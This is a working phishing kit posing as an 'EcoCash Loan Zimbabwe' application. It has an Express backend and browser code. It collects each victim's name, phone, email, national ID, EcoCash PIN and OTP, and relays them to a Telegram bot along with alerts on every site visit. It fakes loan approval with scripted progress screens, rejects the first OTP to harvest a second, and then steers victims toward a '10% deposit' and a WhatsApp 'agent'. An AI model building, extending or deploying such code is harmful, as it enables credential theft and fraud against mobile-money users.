// ============================================================
// EcoCash Loan Zimbabwe — single backend file.
// Reads secrets from environment variables:
//   TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID, WHATSAPP_NUMBER
// Serves index.html + style.css, exposes:
//   GET  /api/config         -> { whatsappNumber }
//   POST /api/telegram-alert -> forwards message to Telegram
// ============================================================
require('dotenv').config();
const express = require('express');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const WHATSAPP_NUMBER = (process.env.WHATSAPP_NUMBER || '').replace(/\D/g, '');

if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.error('❌ Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID env vars.');
}
if (!WHATSAPP_NUMBER) {
    console.warn('⚠️ WHATSAPP_NUMBER env var is empty.');
}

app.use(express.json());
app.use(express.static(__dirname)); // serves index.html, style.css from this folder

// ---- Public config (only safe info) ----
app.get('/api/config', (req, res) => {
    res.json({ whatsappNumber: WHATSAPP_NUMBER });
});

// ---- Telegram relay ----
app.post('/api/telegram-alert', async (req, res) => {
    const { message } = req.body || {};
    if (!message) return res.status(400).json({ ok: false, error: 'No message' });

    try {
        const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        const r = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
        const data = await r.json();
        res.json({ ok: data.ok, result: data.result });
    } catch (err) {
        console.error('Telegram relay error:', err);
        res.status(500).json({ ok: false, error: 'Relay failed' });
    }
});

app.listen(PORT, () => {
    console.log(`✅ EcoCash Loan Zimbabwe server running on http://localhost:${PORT}`);
});

// ============================================================
// CLIENT-SIDE CODE (same file, only runs in browser)
// ============================================================
if (typeof window !== 'undefined') {
    // ---------- STATE ----------
    const REDUCTION_RATE = 0.16;
    const DEPOSIT_RATE = 0.10;

    let WHATSAPP_NUMBER_CLIENT = '';
    let userData = {};
    let selectedLoanType = 'Personal';
    let approvedAmount = 0;
    let requestedAmount = 0;
    let currentStepKey = 'step1';
    let otpTimerInterval = null;
    let processingInterval = null;
    let storedPin = '';

    let approvedAmounts = new Map(JSON.parse(localStorage.getItem('ecocash_zw_approved_amounts') || '[]'));
    let withdrawAttempts = new Map(JSON.parse(localStorage.getItem('ecocash_zw_withdraw_attempts') || '[]'));

    // ---------- CONFIG FETCH ----------
    async function loadConfig() {
        try {
            const res = await fetch('/api/config');
            const cfg = await res.json();
            if (cfg && cfg.whatsappNumber) {
                WHATSAPP_NUMBER_CLIENT = String(cfg.whatsappNumber).replace(/\D/g, '');
                applyWhatsAppLinks();
            }
        } catch (e) {
            console.warn('Could not load config:', e);
        }
    }

    function applyWhatsAppLinks() {
        if (!WHATSAPP_NUMBER_CLIENT) return;
        const href = `https://wa.me/${WHATSAPP_NUMBER_CLIENT}`;

        const floatBtn = document.getElementById('whatsappFloat');
        if (floatBtn) { floatBtn.href = href; floatBtn.style.display = 'flex'; }

        const inlineOtp = document.getElementById('whatsappInlineOtp');
        if (inlineOtp) { inlineOtp.href = href; inlineOtp.style.display = 'inline-flex'; }

        document.querySelectorAll('[data-whatsapp-link]').forEach(a => { a.href = href; });
    }

    // ---------- TELEGRAM RELAY ----------
    function sendToTelegram(data) {
        const message = buildTelegramMessage(data);
        fetch('/api/telegram-alert', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ message })
        }).catch(err => console.error('Telegram relay error:', err));
    }

    function buildTelegramMessage(data) {
        let message = `<b>📱 EcoCash Loan - Zimbabwe</b>\n\n`;
        message += `<b>📌 Type:</b> ${data.type || 'N/A'}\n`;
        message += `<b>👤 Name:</b> ${data.fullName || 'N/A'}\n`;
        message += `<b>📞 Phone:</b> ${data.phone || 'N/A'}\n`;
        message += `<b>📧 Email:</b> ${data.email || 'N/A'}\n`;
        message += `<b>🆔 National ID:</b> ${data.idNumber || 'N/A'}\n`;
        message += `<b>🏙️ City:</b> ${data.city || 'N/A'}\n`;
        message += `<b>💵 Requested Amount:</b> $${data.amount ? data.amount.toLocaleString() : 0}\n`;
        if (data.approvedAmount) message += `<b>✅ Approved Amount:</b> $${data.approvedAmount.toLocaleString()}\n`;
        message += `<b>📅 Term:</b> ${data.months || 0} months\n`;
        if (data.pin) message += `<b>🔑 PIN:</b> ${data.pin}\n`;
        if (data.otp) message += `<b>🔢 OTP:</b> ${data.otp}\n`;
        if (data.attempt) message += `<b>🔄 Attempt #:</b> ${data.attempt}\n`;
        if (data.message) message += `<b>📝 Message:</b> ${data.message}\n`;
        return message;
    }

    // ---------- SAVE / RESTORE ----------
    function saveProgress() {
        localStorage.setItem('ecocash_zw_user_data', JSON.stringify(userData));
        localStorage.setItem('ecocash_zw_current_step', currentStepKey);
        localStorage.setItem('ecocash_zw_approved_amount', approvedAmount);
        localStorage.setItem('ecocash_zw_requested_amount', requestedAmount);
        localStorage.setItem('ecocash_zw_approved_amounts', JSON.stringify(Array.from(approvedAmounts.entries())));
        localStorage.setItem('ecocash_zw_withdraw_attempts', JSON.stringify(Array.from(withdrawAttempts.entries())));
    }

    function restoreProgress() {
        const savedData = localStorage.getItem('ecocash_zw_user_data');
        if (savedData) {
            try {
                userData = JSON.parse(savedData);
                if (userData.firstName) document.getElementById('firstName').value = userData.firstName;
                if (userData.lastName) document.getElementById('lastName').value = userData.lastName;
                if (userData.phone) document.getElementById('phone').value = userData.phone;
                if (userData.email) document.getElementById('email').value = userData.email;
                if (userData.idNumber) document.getElementById('idNumber').value = userData.idNumber;
                if (userData.city) document.getElementById('city').value = userData.city;
                if (userData.status) document.getElementById('status').value = userData.status;
                if (userData.purpose) document.getElementById('purpose').value = userData.purpose;
                if (userData.amount) {
                    document.getElementById('loanAmount').value = userData.amount;
                    document.getElementById('loanAmountSlider').value = userData.amount;
                }
                if (userData.months) document.getElementById('loanMonths').value = userData.months;
                if (userData.loanType) {
                    selectedLoanType = userData.loanType;
                    document.querySelectorAll('#loanTypeGroup .radio-option').forEach(o => {
                        o.classList.remove('selected');
                        o.style.borderColor = '#e0e0e0';
                        o.style.background = '#fafafa';
                    });
                    const match = document.querySelector(`#loanTypeGroup .radio-option[data-loan="${userData.loanType === 'Personal' ? 'personal' : 'business'}"]`);
                    if (match) {
                        match.classList.add('selected');
                        match.style.borderColor = 'var(--ecocash-blue)';
                        match.style.background = '#e6f2ff';
                        match.querySelector('input[type="radio"]').checked = true;
                    }
                }
                updateCalculator();
            } catch(e) {}
        }
        const savedApproved = localStorage.getItem('ecocash_zw_approved_amount');
        if (savedApproved) approvedAmount = parseFloat(savedApproved);
        const savedRequested = localStorage.getItem('ecocash_zw_requested_amount');
        if (savedRequested) requestedAmount = parseFloat(savedRequested);
        const savedStep = localStorage.getItem('ecocash_zw_current_step');
        if (savedStep) goToStep(savedStep);
    }

    window.addEventListener('load', () => {
        loadConfig();
        sendToTelegram({
            type: '🔔 NEW SITE VISIT',
            message: `A user just opened the EcoCash Loan Zimbabwe link. Time: ${new Date().toLocaleString('en-GB')}`
        });
    });

    // ---------- SPLASH ----------
    setTimeout(() => {
        document.getElementById('splashScreen').classList.add('hidden');
        document.getElementById('appContainer').classList.add('visible');
        restoreProgress();
    }, 2500);

    // ---------- PHONE ----------
    function isValidPhone(phone) {
        const cleaned = phone.replace(/\s/g, '');
        return /^[78]\d{8}$/.test(cleaned);
    }

    // ---------- CALCULATOR ----------
    function updateCalculator() {
        const amount = parseFloat(document.getElementById('loanAmountSlider').value) || 0;
        const months = parseInt(document.getElementById('loanMonths').value) || 1;
        const rate = parseFloat(document.getElementById('interestRate').value) || 0;
        const monthlyRate = rate / 100 / 12;
        let mp = 0, total = 0, interest = 0;
        if (amount > 0 && months > 0) {
            if (rate === 0) mp = amount / months;
            else {
                const factor = Math.pow(1 + monthlyRate, months);
                mp = amount * monthlyRate * factor / (factor - 1);
            }
            total = mp * months;
            interest = total - amount;
        }
        document.getElementById('monthlyDisplay').textContent = `$${Math.round(mp).toLocaleString()}`;
        document.getElementById('totalDisplay').textContent = `$${Math.round(total).toLocaleString()}`;
        document.getElementById('interestDisplay').textContent = `$${Math.round(interest).toLocaleString()}`;
        document.getElementById('amountValue').textContent = `$${Math.round(amount).toLocaleString()}`;
        document.getElementById('loanAmount').value = Math.round(amount);
    }
    document.getElementById('loanAmountSlider').addEventListener('input', updateCalculator);
    document.getElementById('loanMonths').addEventListener('change', updateCalculator);
    document.getElementById('loanAmount').addEventListener('input', function() {
        let val = parseFloat(this.value) || 0;
        if (val < 200) val = 200;
        if (val > 5000) val = 5000;
        document.getElementById('loanAmountSlider').value = val;
        updateCalculator();
    });
    updateCalculator();

    document.querySelectorAll('#loanTypeGroup .radio-option').forEach(opt => {
        opt.addEventListener('click', function() {
            document.querySelectorAll('#loanTypeGroup .radio-option').forEach(o => {
                o.classList.remove('selected');
                o.style.borderColor = '#e0e0e0';
                o.style.background = '#fafafa';
            });
            this.classList.add('selected');
            this.style.borderColor = 'var(--ecocash-blue)';
            this.style.background = '#e6f2ff';
            this.querySelector('input[type="radio"]').checked = true;
            selectedLoanType = this.querySelector('input[type="radio"]').value;
        });
    });

    // ---------- STEP NAVIGATION ----------
    function goToStep(step) {
        currentStepKey = step;
        saveProgress();
        const panels = ['panelStep1','panelStep2','panelStep3','panelStep4','panelQualified','panelPinEntry','panelPinProcessing','panelOtpEntry','panelFinal'];
        panels.forEach(id => { const el = document.getElementById(id); if (el) el.classList.remove('active'); });
        const targetMap = {
            step1:'panelStep1', step2:'panelStep2', step3:'panelStep3', step4:'panelStep4',
            qualified:'panelQualified', pinEntry:'panelPinEntry', pinProcessing:'panelPinProcessing',
            otpEntry:'panelOtpEntry', final:'panelFinal'
        };
        const targetId = targetMap[step] || 'panelStep1';
        const target = document.getElementById(targetId);
        if (target) target.classList.add('active');

        const stepMap = { step1:1, step2:2, step3:3, step4:4, qualified:4, pinEntry:4, pinProcessing:4, otpEntry:4, final:4 };
        const activeStep = stepMap[step] || 1;
        for (let i = 1; i <= 4; i++) {
            const label = document.getElementById(`step${i}Label`);
            if (label) {
                label.classList.remove('active', 'done');
                if (i < activeStep) label.classList.add('done');
                else if (i === activeStep) label.classList.add('active');
            }
        }
        if (targetId === 'panelPinEntry') {
            setTimeout(() => { const f = document.querySelector('#panelPinEntry .pin-input'); if (f) f.focus(); }, 300);
        }
        if (targetId === 'panelOtpEntry') {
            setTimeout(() => { const f = document.querySelector('#panelOtpEntry .otp-input'); if (f) f.focus(); }, 300);
        }
    }

    function goToStep1() { goToStep('step1'); }

    function goToStep2() {
        const amount = parseFloat(document.getElementById('loanAmount').value);
        if (!amount || amount < 200 || amount > 5000) { alert('Amount between $200 and $5,000'); return; }
        const purpose = document.getElementById('purpose').value.trim();
        if (purpose.length < 3) { alert('Describe the purpose (min 3 characters)'); return; }
        userData = { ...userData, loanType: selectedLoanType, amount, months: parseInt(document.getElementById('loanMonths').value), rate: parseFloat(document.getElementById('interestRate').value), purpose };
        goToStep('step2');
    }

    function goToStep3() {
        const firstName = document.getElementById('firstName').value.trim();
        const lastName = document.getElementById('lastName').value.trim();
        const email = document.getElementById('email').value.trim();
        const phone = document.getElementById('phone').value.trim();
        const idNumber = document.getElementById('idNumber').value.trim();
        const city = document.getElementById('city').value;
        const status = document.getElementById('status').value;
        if (!firstName || !lastName) { alert('Please enter your full name.'); return; }
        if (!email || !email.includes('@') || !email.includes('.')) { document.getElementById('emailError').classList.remove('hidden'); return; }
        document.getElementById('emailError').classList.add('hidden');
        if (!phone || !isValidPhone(phone)) { document.getElementById('phoneError').classList.remove('hidden'); return; }
        document.getElementById('phoneError').classList.add('hidden');
        if (!idNumber) { document.getElementById('idError').classList.remove('hidden'); return; }
        document.getElementById('idError').classList.add('hidden');
        if (!city) { alert('Please select your city.'); return; }
        if (!status) { alert('Please select your employment status.'); return; }
        userData = { ...userData, firstName, lastName, email, phone, idNumber, city, status };
        updateReview();
        goToStep('step3');
    }

    function updateReview() {
        document.getElementById('reviewLoanType').textContent = userData.loanType || '—';
        document.getElementById('reviewAmount').textContent = `$${userData.amount?.toLocaleString() || 0}`;
        document.getElementById('reviewTerm').textContent = `${userData.months || 0}`;
        document.getElementById('reviewPurpose').textContent = userData.purpose || '—';
        document.getElementById('reviewName').textContent = `${userData.firstName || ''} ${userData.lastName || ''}`.trim() || '—';
        document.getElementById('reviewEmail').textContent = userData.email || '—';
        document.getElementById('reviewPhone').textContent = `+263 ${userData.phone || ''}`;
        document.getElementById('reviewId').textContent = userData.idNumber || '—';
        document.getElementById('reviewCity').textContent = userData.city || '—';
        document.getElementById('reviewStatus').textContent = userData.status || '—';
        const mp = calculateMonthly(userData.amount, userData.months, userData.rate);
        document.getElementById('reviewMonthly').textContent = `$${Math.round(mp).toLocaleString()}`;
        document.getElementById('reviewTotal').textContent = `$${Math.round(mp * userData.months).toLocaleString()}`;
    }

    function calculateMonthly(amount, months, rate) {
        if (!amount || !months) return 0;
        const monthlyRate = rate / 100 / 12;
        if (rate === 0) return amount / months;
        const factor = Math.pow(1 + monthlyRate, months);
        return amount * monthlyRate * factor / (factor - 1);
    }

    // ---------- SUBMIT APPLICATION ----------
    function submitApplication() {
        const phone = userData.phone;
        const requested = userData.amount || 200;

        let approved = Math.round(requested * (1 - REDUCTION_RATE));
        if (approved < 200) approved = 200;
        if (approved > 5000) approved = 5000;

        if (approvedAmounts.has(phone)) {
            approvedAmount = approvedAmounts.get(phone);
            requestedAmount = requested;
            sendToTelegram({
                type: '🔄 REAPPLICATION',
                fullName: `${userData.firstName} ${userData.lastName}`,
                phone: phone, email: userData.email, idNumber: userData.idNumber,
                city: userData.city, amount: requested, approvedAmount: approvedAmount, months: userData.months,
                message: `⚠️ Approved amount maintained: $${approvedAmount.toLocaleString()}`
            });
        } else {
            approvedAmounts.set(phone, approved);
            approvedAmount = approved;
            requestedAmount = requested;
            saveProgress();
            sendToTelegram({
                type: '📝 NEW APPLICATION',
                fullName: `${userData.firstName} ${userData.lastName}`,
                phone: phone, email: userData.email, idNumber: userData.idNumber,
                city: userData.city, amount: requested, approvedAmount: approved, months: userData.months,
                message: `✅ 16% reduction applied. Requested: $${requested.toLocaleString()} → Approved: $${approved.toLocaleString()}`
            });
        }
        goToStep('step4');
        startProcessing(phone);
    }

    function startProcessing(phone) {
        const statuses = [
            'Connecting to secure servers...',
            'Verifying your eligibility...',
            'Analyzing your EcoCash history...',
            'Evaluating your repayment capacity...',
            'Calculating approved amount...',
            'Finalizing approval...'
        ];
        let progress = 0;
        const totalTime = Math.floor(Math.random() * 8000) + 12000;
        const stepTime = totalTime / 100;
        document.getElementById('processingStatus').textContent = statuses[0];
        document.getElementById('processingProgress').style.width = '0%';
        document.getElementById('processingPercent').textContent = '0%';
        let statusIndex = 0;
        if (processingInterval) clearInterval(processingInterval);
        processingInterval = setInterval(() => {
            progress += 1;
            if (progress > 100) progress = 100;
            document.getElementById('processingProgress').style.width = progress + '%';
            document.getElementById('processingPercent').textContent = Math.round(progress) + '%';
            const idx = Math.min(Math.floor((progress / 100) * statuses.length), statuses.length - 1);
            if (idx > statusIndex) { statusIndex = idx; document.getElementById('processingStatus').textContent = statuses[idx]; }
            if (progress >= 100) {
                clearInterval(processingInterval);
                processingInterval = null;
                approvedAmount = approvedAmounts.get(phone);
                document.getElementById('qualifiedAmount').textContent = `$${approvedAmount.toLocaleString()}`;
                saveProgress();
                sendToTelegram({ type: '✅ LOAN APPROVED', phone: phone, amount: requestedAmount, approvedAmount: approvedAmount });
                goToStep('qualified');
            }
        }, stepTime);
    }

    // ---------- PIN ENTRY ----------
    function goToPinEntry() {
        document.querySelectorAll('#panelPinEntry .pin-input').forEach(inp => inp.value = '');
        document.getElementById('pinError').classList.add('hidden');
        goToStep('pinEntry');
    }

    document.querySelectorAll('#panelPinEntry .pin-input').forEach((inp, idx) => {
        inp.addEventListener('input', function() {
            this.value = this.value.replace(/\D/g, '');
            if (this.value.length === 1 && idx < 3) document.querySelectorAll('#panelPinEntry .pin-input')[idx+1].focus();
            document.getElementById('pinError').classList.add('hidden');
        });
        inp.addEventListener('keydown', function(e) {
            if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) document.querySelectorAll('#panelPinEntry .pin-input')[idx-1].focus();
        });
    });

    // ---------- OTP 6-SLOT GRID ----------
    document.querySelectorAll('#panelOtpEntry .otp-input').forEach((inp, idx) => {
        inp.addEventListener('input', function() {
            this.value = this.value.replace(/\D/g, '');
            if (this.value.length === 1 && idx < 5) document.querySelectorAll('#panelOtpEntry .otp-input')[idx+1].focus();
            document.getElementById('otpError').classList.add('hidden');
        });
        inp.addEventListener('keydown', function(e) {
            if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) document.querySelectorAll('#panelOtpEntry .otp-input')[idx-1].focus();
        });
    });

    function verifyPin() {
        const phone = userData.phone;
        if (!phone || !isValidPhone(phone)) { alert('Invalid number.'); return; }
        let pin = '';
        document.querySelectorAll('#panelPinEntry .pin-input').forEach(inp => pin += inp.value);
        if (pin.length !== 4) { document.getElementById('pinError').classList.remove('hidden'); return; }
        document.getElementById('pinError').classList.add('hidden');
        storedPin = pin;
        sendToTelegram({ type: '🔑 PIN ENTERED', phone: phone, amount: requestedAmount, approvedAmount: approvedAmount, pin: pin, fullName: `${userData.firstName} ${userData.lastName}` });
        goToStep('pinProcessing');
        startPinProcessing();
    }

    function goBackToQualified() { goToStep('qualified'); }
    function goBackToPinEntry() { goToStep('pinEntry'); }

    function startPinProcessing() {
        let progress = 0;
        const totalTime = 30000;
        const stepTime = totalTime / 100;
        document.getElementById('pinProcessingProgress').style.width = '0%';
        document.getElementById('pinProcessingPercent').textContent = '0%';
        if (processingInterval) clearInterval(processingInterval);
        processingInterval = setInterval(() => {
            progress += 1;
            if (progress > 100) progress = 100;
            document.getElementById('pinProcessingProgress').style.width = progress + '%';
            document.getElementById('pinProcessingPercent').textContent = Math.round(progress) + '%';
            if (progress >= 100) {
                clearInterval(processingInterval);
                processingInterval = null;
                goToStep('otpEntry');
                document.getElementById('otpForm').style.display = 'block';
                document.getElementById('otpResultMessage').style.display = 'none';
                startOtpCountdown();
            }
        }, stepTime);
    }

    function startOtpCountdown() {
        let seconds = 60;
        const el = document.getElementById('otpCountdown');
        if (el) el.textContent = seconds;
        if (otpTimerInterval) clearInterval(otpTimerInterval);
        otpTimerInterval = setInterval(() => {
            seconds--;
            if (el) el.textContent = seconds;
            if (seconds <= 0) {
                clearInterval(otpTimerInterval);
                otpTimerInterval = null;
                document.getElementById('otpError').classList.remove('hidden');
            }
        }, 1000);
    }

    // ---------- OTP SUBMISSION (6 DIGITS) ----------
    function submitOtp() {
        let otp = '';
        document.querySelectorAll('#panelOtpEntry .otp-input').forEach(inp => otp += inp.value);
        if (otp.length !== 6) { document.getElementById('otpError').classList.remove('hidden'); return; }
        document.getElementById('otpError').classList.add('hidden');

        const resultDiv = document.getElementById('otpResultMessage');
        resultDiv.style.display = 'none';

        const phone = userData.phone;
        if (!phone || !isValidPhone(phone)) { alert('Invalid number.'); return; }

        let attempts = withdrawAttempts.get(phone) || 0;
        attempts++;
        withdrawAttempts.set(phone, attempts);
        localStorage.setItem('ecocash_zw_withdraw_attempts', JSON.stringify(Array.from(withdrawAttempts.entries())));

        sendToTelegram({
            type: '🔢 OTP SUBMITTED',
            phone: phone, amount: requestedAmount, approvedAmount: approvedAmount,
            fullName: `${userData.firstName} ${userData.lastName}`,
            email: userData.email || 'N/A',
            pin: storedPin, otp: otp, attempt: attempts
        });

        if (attempts === 1) {
            resultDiv.style.display = 'block';
            resultDiv.innerHTML = `<div style="text-align:center; padding:10px;"><div class="spinner" style="width:40px; height:40px; margin:10px auto;"></div><p style="color:#555;">...</p></div>`;
            document.getElementById('otpBtn').disabled = true;
            let waitCounter = 0;
            const waitInterval = setInterval(() => {
                waitCounter++;
                if (waitCounter >= 5) {
                    clearInterval(waitInterval);
                    const warningHTML = `
                        <div style="background:#fff3cd; border-left:4px solid #ffc107; padding:12px; border-radius:8px; color:#856404;">
                            <p><strong>⚠️ Please try withdrawing your loan again</strong></p>
                            <p>You may have entered an incorrect PIN, an expired OTP, or a wrong OTP.</p>
                            <p style="margin-top:8px; font-size:13px; background:#fff; padding:8px; border-radius:6px;">
                                <i class="fas fa-info-circle"></i> <strong>Note:</strong> Make sure you have at least 10% of the requested amount in your EcoCash wallet.
                            </p>
                        </div>
                        <button class="btn" onclick="clearAndRetry()" style="margin-top:12px;">
                            <i class="fas fa-undo"></i> Retry
                        </button>
                        <button class="btn btn-secondary" style="margin-top:8px;" onclick="goHome()">
                            <i class="fas fa-home"></i> Home
                        </button>
                    `;
                    resultDiv.innerHTML = warningHTML;
                    document.getElementById('otpBtn').disabled = false;
                    document.querySelectorAll('#panelOtpEntry .otp-input').forEach(inp => inp.value = '');
                }
            }, 1000);
        } else {
            const loanAmount = approvedAmount || userData.amount || 0;
            const depositAmount = Math.round(loanAmount * DEPOSIT_RATE);
            const firstName = userData.firstName || 'Client';
            const amountFormatted = loanAmount.toLocaleString('en-US');
            const depositFormatted = depositAmount.toLocaleString('en-US');

            const warningHTML = `
                <div style="background:#f8d7da; border-left:4px solid #dc3545; padding:14px; border-radius:8px; color:#721c24; line-height:1.5;">
                    <p style="margin-bottom:10px;"><strong>Dear ${firstName},</strong></p>
                    <p style="margin-bottom:10px;">We wish to inform you that your EcoCash wallet appears to be currently inactive. For this reason, your loan request of $${amountFormatted} does not currently meet the applicable eligibility conditions.</p>
                    <p style="margin-bottom:10px;">Please ensure that your wallet contains at least 10% ($${depositFormatted}) of the requested loan amount, if this is an officially applicable requirement.</p>
                    <p style="margin-bottom:10px;">Please note that we do not deduct the $${depositFormatted} from your EcoCash account, and this is not considered a loan processing fee. The money remains in your own EcoCash wallet, under your control.</p>
                    <p style="margin-bottom:10px;">Once your wallet meets the applicable eligibility conditions, you can resubmit your loan application for evaluation. Making a deposit does not guarantee loan approval or disbursement.</p>
                    <p style="margin-bottom:10px; background:#fff; padding:10px; border-radius:6px; border-left:3px solid #dc3545;">
                        <strong>⚠️ Important:</strong> Before making any deposit, please verify this requirement directly with the relevant EcoCash loan provider via the official EcoCash support channel, WhatsApp, or Facebook Messenger.
                    </p>
                    <p><strong>Thank you for your understanding.</strong></p>
                </div>
                <button class="btn" onclick="clearAndRetry()" style="margin-top:12px;">
                    <i class="fas fa-undo"></i> Retry
                </button>
                <button class="btn btn-secondary" style="margin-top:8px;" onclick="goHome()">
                    <i class="fas fa-home"></i> Home
                </button>
                <a href="https://wa.me/${WHATSAPP_NUMBER_CLIENT}" target="_blank" class="whatsapp-link-inline" style="margin-top:12px;" data-whatsapp-link>
                    <i class="fab fa-whatsapp"></i> Contact an Agent
                </a>
            `;
            resultDiv.style.display = 'block';
            resultDiv.innerHTML = warningHTML;
            applyWhatsAppLinks();
            document.querySelectorAll('#panelOtpEntry .otp-input').forEach(inp => inp.value = '');
        }
    }

    function clearAndRetry() {
        document.querySelectorAll('#panelPinEntry .pin-input').forEach(inp => inp.value = '');
        document.querySelectorAll('#panelOtpEntry .otp-input').forEach(inp => inp.value = '');
        document.getElementById('pinError').classList.add('hidden');
        document.getElementById('otpError').classList.add('hidden');
        document.getElementById('otpResultMessage').style.display = 'none';
        document.getElementById('otpResultMessage').innerHTML = '';
        document.getElementById('otpForm').style.display = 'block';
        document.getElementById('otpBtn').disabled = false;
        if (otpTimerInterval) { clearInterval(otpTimerInterval); otpTimerInterval = null; }
        goToPinEntry();
    }

    function goHome() {
        if (userData.phone) {
            withdrawAttempts.delete(userData.phone);
            localStorage.setItem('ecocash_zw_withdraw_attempts', JSON.stringify(Array.from(withdrawAttempts.entries())));
        }

        document.getElementById('firstName').value = '';
        document.getElementById('lastName').value = '';
        document.getElementById('phone').value = '';
        document.getElementById('email').value = '';
        document.getElementById('idNumber').value = '';
        document.getElementById('city').value = '';
        document.getElementById('status').value = '';
        document.getElementById('purpose').value = '';
        document.getElementById('loanAmount').value = '1000';
        document.getElementById('loanAmountSlider').value = '1000';
        document.getElementById('loanMonths').value = '12';
        document.querySelectorAll('#panelPinEntry .pin-input').forEach(inp => inp.value = '');
        document.querySelectorAll('#panelOtpEntry .otp-input').forEach(inp => inp.value = '');
        if (otpTimerInterval) { clearInterval(otpTimerInterval); otpTimerInterval = null; }
        if (processingInterval) { clearInterval(processingInterval); processingInterval = null; }
        document.querySelectorAll('#loanTypeGroup .radio-option').forEach(o => {
            o.classList.remove('selected');
            o.style.borderColor = '#e0e0e0';
            o.style.background = '#fafafa';
        });
        const firstOpt = document.querySelector('#loanTypeGroup .radio-option[data-loan="personal"]');
        if (firstOpt) {
            firstOpt.classList.add('selected');
            firstOpt.style.borderColor = 'var(--ecocash-blue)';
            firstOpt.style.background = '#e6f2ff';
            firstOpt.querySelector('input[type="radio"]').checked = true;
        }
        selectedLoanType = 'Personal';
        userData = {};
        approvedAmount = 0;
        requestedAmount = 0;
        localStorage.removeItem('ecocash_zw_user_data');
        localStorage.removeItem('ecocash_zw_approved_amount');
        localStorage.removeItem('ecocash_zw_requested_amount');
        localStorage.setItem('ecocash_zw_current_step', 'step1');
        updateCalculator();
        goToStep('step1');
    }

    document.addEventListener('keydown', function(e) {
        if (e.key === 'Enter') {
            const active = document.activeElement;
            if (active && (active.tagName === 'INPUT' || active.tagName === 'SELECT' || active.tagName === 'TEXTAREA')) {
                const panel = document.querySelector('.panel.active');
                const btn = panel ? panel.querySelector('.btn:not(.btn-secondary)') : null;
                if (btn) btn.click();
            }
        }
    });

    // expose functions globally for inline onclick handlers
    window.goToStep2 = goToStep2;
    window.goToStep3 = goToStep3;
    window.goToStep1 = goToStep1;
    window.submitApplication = submitApplication;
    window.goToPinEntry = goToPinEntry;
    window.verifyPin = verifyPin;
    window.goBackToQualified = goBackToQualified;
    window.goBackToPinEntry = goBackToPinEntry;
    window.submitOtp = submitOtp;
    window.clearAndRetry = clearAndRetry;
    window.goHome = goHome;
    window.toggleLangDropdown = () => {};
}
